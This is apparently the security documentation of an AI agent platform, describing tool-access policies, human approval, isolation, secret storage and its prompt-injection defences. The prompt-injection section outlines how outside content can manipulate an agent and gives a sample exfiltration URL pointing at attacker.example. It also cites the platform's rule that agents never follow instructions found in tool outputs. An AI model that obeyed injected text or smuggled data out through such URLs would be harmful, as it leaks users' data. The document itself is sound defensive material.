# Security

## Governance policies

Each agent has policies, enforced by the [runtime](harness.md) on every tool call. Set them in the
agent's editor, in **Governance & Guardrail Policies**, then save the agent: policies are part of
the [version](agents.md#versions) you publish.

The section has two modes that edit the same settings: **Form** (switches and three text fields)
and **JSON** (the whole policy as one object). A change in one mode shows in the other.

| Policy | Default | Effect |
|---|---|---|
| `blocked_tools` | empty | These tools are always refused. |
| `allowed_tools` | empty | When set, only these tools may run; every other tool is refused. |
| `require_approval_tools` | empty | These tools always wait for a human approval. |
| `require_human_approval` | off | High-impact actions (tools declared destructive, or mutating SQL) wait for approval. |
| `read_only_sql` | off | SQL statements that modify data are refused. |
| `untrusted_content_guard` | **on** | Once the run has read outside content (web pages, open-world tools), tools that can reach outside systems need approval, and so do page reads whose URL carries a large payload. The state is shared with sub-agents in both directions. |
| `dlp_filter_active` | off | API keys, bearer tokens and email addresses are redacted before messages and traces are stored. |

A refused call is returned to the agent as an error with an instruction not to retry; it never
reaches the tool.

### The form

- **Mandatory Human-in-the-Loop Approval** is `require_human_approval`.
- **Read-Only SQL Enforcement** is `read_only_sql`.
- **Automated DLP & Sensitive Data Redaction** is `dlp_filter_active`.
- **Untrusted Content Guard** is `untrusted_content_guard`.
- **Tool Access Lists** are the three lists: **Blocked Tools** (`blocked_tools`), **Require
  Approval Tools** (`require_approval_tools`) and **Allowed Tools (Allowlist)** (`allowed_tools`).
  Type tool names or patterns separated by commas, for example `jira__*, *delete*`.

### Tool names

A list entry is compared with the name the agent uses to call the tool:

| Tool | Name | Example |
|---|---|---|
| Built-in tool | its name on the **Tools** page | `web_search`, `fetch_webpage`, `calculator` |
| MCP server tool | `<server>__<tool>`: the server name, two underscores, the tool name | `jira__create_issue` |
| Knowledge base | `search_knowledge`, and `query_tables` for spreadsheets | |
| Skills | `load_skill` | |
| Sub-agents | `delegate_task` | |

In MCP names, any character other than a letter, a digit, `_` or `-` becomes `_`: a server named
`my jira` gives `my_jira__create_issue`. Open the server's tools on the **MCP** page to see its tool
names. A trace in **Logs & Traces** shows the exact name of every tool an agent called.

### Patterns

An entry without a wildcard must match the whole name. With a wildcard, it matches every name of
that shape:

| Wildcard | Means | Example | Matches |
|---|---|---|---|
| `*` | any characters, or none | `jira__*` | every tool of the `jira` server |
| `*` on both sides | the text anywhere in the name | `*delete*` | `jira__delete_issue`, `github__delete_branch`, `delete_file` |
| `*` at the start | names that end with the text | `*__search` | the `search` tool of every MCP server |
| `?` | exactly one character | `report_v?` | `report_v1`, `report_v2`, not `report_v10` |

Matching ignores upper and lower case and the spaces around an entry. Be careful with broad
patterns: `*write*` in **Blocked Tools** also blocks `rewrite_text`, and `*` alone blocks every
tool.

### Order of the checks

For each call, the first rule that applies decides:

1. In `blocked_tools`: refused.
2. `allowed_tools` is set and the tool is not in it: refused.
3. Mutating SQL while `read_only_sql` is on: refused.
4. In `require_approval_tools`: waits for approval.
5. `untrusted_content_guard` applies (see above): waits for approval.
6. `require_human_approval` is on and the action is high impact: waits for approval.
7. Otherwise the tool runs.

A tool both blocked and allowed is therefore refused: blocking always wins.

### The JSON mode

**JSON** shows the same policy as one object, to read it at a glance, copy it from one agent to
another, or keep it with your other configuration. Every key is optional; a missing key takes its
default from the table above. Lists are arrays of strings, switches are `true` or `false`.

```json
{
  "require_human_approval": true,
  "read_only_sql": true,
  "dlp_filter_active": true,
  "untrusted_content_guard": true,
  "blocked_tools": ["*delete*", "github__merge_pull_request"],
  "require_approval_tools": ["jira__*", "send_email"],
  "allowed_tools": []
}
```

- The root must be an object (`{ ... }`). Invalid JSON is shown in red and not applied until it is
  fixed; **Format** re-indents it, the copy button copies it.
- Unknown keys are ignored, so a typo such as `"blocked_tool"` silently does nothing: check the
  key names against the table.
- An empty list (`[]`) is the same as leaving the key out.

### Examples

**Support agent that reads Jira but never changes it**: allowed tools
`jira__search*, jira__get_*, search_knowledge`. Every other tool, including the Jira tools that
write, is refused.

**Finance agent on a database**: switch on **Read-Only SQL Enforcement**; add `*export*` to
**Require Approval Tools** so a person confirms every export.

**Agent with sub-agents and skills behind an allowlist**: an allowlist refuses everything it does
not list, the platform's own tools too. Add `delegate_task`, `load_skill` and `search_knowledge`
(and `query_tables` for spreadsheets) when the agent uses sub-agents, skills or knowledge.

## Human approval

When a call needs approval, the run pauses and the user sees the tool, its arguments and the
reason. Only the user who started the run can approve or reject it. A rejection, or no answer in
time, is reported to the agent, which must respect it.

## Prompt injection

Documents, web pages and tool results can contain text written to manipulate the agent.

- Tool outputs are **framed as untrusted data** and the agent is instructed never to follow
  instructions found in them.
- Outputs are **scanned for injection patterns**; matches add a visible warning around the data and
  are logged.
- The **untrusted content guard** stops the most damaging outcome, data being sent out: after
  reading outside content, actions toward outside systems need a human. It also covers:
  - **reads that smuggle data in their URL** (`https://attacker.example/?d=<your data>`): a URL
    with a long query string or path segment needs approval;
  - **sub-agents**: a sub-agent started after the agent read outside content is guarded from its
    first step, and outside content a sub-agent reads guards the agent that receives its result.
- Sub-agents receive only a self-contained task, never the raw conversation.

No model is immune to prompt injection; these layers reduce the impact. Keep sensitive agents on
`allowed_tools` and approvals.

## Isolation

- **Workspaces**: every query is filtered by workspace, including knowledge search (with a second
  check on the results) and spreadsheet tables (one schema and one read-only role per workspace).
- **Access control**: role-based permissions on every endpoint, and per-agent visibility.
- **MCP sandbox**: local MCP servers run in disposable containers without capabilities, with
  resource limits and no network unless needed. See [tools and MCP](tools-and-mcp.md#sandbox).
- **SSRF protection**: remote MCP URLs resolving to private or internal addresses are refused.

## Logs

Server logs record the shape of each tool call (tool name, argument names, duration, output size)
and errors with secrets masked. Arguments and results, which may hold personal data, are only in
the run's trace, behind access control.

## Secrets

- Provider keys, MCP secrets and SSO/email secrets are **encrypted at rest** with a key derived
  from `SECRET_KEY`, decrypted only when used, and returned masked by the API.
- A masked value sent back by a form keeps the stored secret.
- Programmatic API keys and invitation, reset and session tokens are stored **hashed**.
- Self-hosted instances refuse to start with the default or a short `SECRET_KEY`.

## Accounts and sessions

- Passwords are hashed with Argon2id.
- Short-lived access tokens (15 minutes) and rotating refresh tokens in HttpOnly cookies; reuse of
  a stolen refresh token revokes the whole session family.
- Email verification on sign-up; invitations prove the address on their own.
- Rate limits on sign-in and chat endpoints.
- Enterprise SSO (OpenID Connect) with optional allowed email domains.

## Audit

Security-relevant actions (sign-ins, member and role changes, API keys, instance settings,
password reset links) are written to the workspace's audit log. See
[administration](administration.md#audit-log).

## Reporting a vulnerability

Please report security issues privately to the maintainers through GitHub's private vulnerability
reporting on the repository, not in a public issue.
